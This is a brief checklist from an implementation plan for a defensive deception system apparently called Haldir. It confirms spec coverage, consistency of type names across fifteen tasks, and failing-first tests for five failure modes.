- **Spec coverage checked:** Every section of `docs/superpowers/specs/2026-12-19-haldir-design.md` (TLA+, Kani 1–4 + XDP ABI, DST, Honeyval, Zero-Mock E2E 1–8, Dual-Mode HTTP/API/MCP with Option A transparent inline MCP + Standalone Streamable HTTP & HTTP+SSE, universal `/_haldir/check` + `PROXY protocol v2` + 6 proxy configs, stateful `russh` SSH + slow tarpit, real SQLite WAL + outbox, OpenAI-compat LLM + circuit breaker + `PassiveOnlySanitizer`, `aya` Linux eBPF/XDP, Cilium Tetragon JSON/gRPC + `TracingPolicy` YAMLs) maps to an explicit task.
- **Type consistency checked:** `HaldirConfig`, `ActorKey`, `ActorClass`, `ContainmentState`, `Observation`, `CoreEffect`, `EnforcementAction`, `EnforcementCommand`, `CanaryId`, `CanaryKind`, `SafeDeceptionPayload`, `VirtualFs`, `VfsDelta`, `BanTable`, `Enforcer`, `SqliteStore`, `DeceptionLlm`, `XdpVerdict` match identically across all 15 tasks.
- **Review Focus checked:** All 5 failure modes are pinned with explicit failing-first tests in Tasks 1, 2, 4, 5, 6, 7, 8, 9, 11, and 14.
